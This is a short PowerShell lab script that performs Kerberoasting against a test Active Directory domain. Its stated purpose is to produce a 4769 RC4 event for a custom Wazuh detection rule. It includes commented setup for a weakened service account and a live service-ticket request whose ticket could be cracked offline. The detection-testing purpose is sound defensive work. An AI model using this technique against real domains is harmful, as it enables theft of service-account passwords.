# Attack 2 - Kerberoasting (MITRE T1558.003)
# Lab use only. Requesting a service ticket for an SPN; the ticket is encrypted
# with the service account's password and could be cracked offline.
# Generates 4769 with RC4 (0x17) on the DC -> custom Wazuh rule 100100.

# --- lab setup: create a kerberoastable service account (run once) ---
# New-ADUser -Name "svc-sql" -SamAccountName "svc-sql" `
#   -UserPrincipalName "svc-sql@testlab.local" `
#   -Path "OU=Users,OU=Lab,DC=testlab,DC=local" `
#   -AccountPassword (Read-Host -AsSecureString "svc-sql password") -Enabled $true
# setspn -S "MSSQL/sql01.testlab.local:1433" svc-sql
# Set-ADUser svc-sql -Replace @{"msDS-SupportedEncryptionTypes"=4}   # force RC4

# --- the attack: request the service ticket ---
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken `
    -ArgumentList "MSSQL/sql01.testlab.local:1433"

# Inspect the cached ticket (RC4 = kerberoastable):
# klist
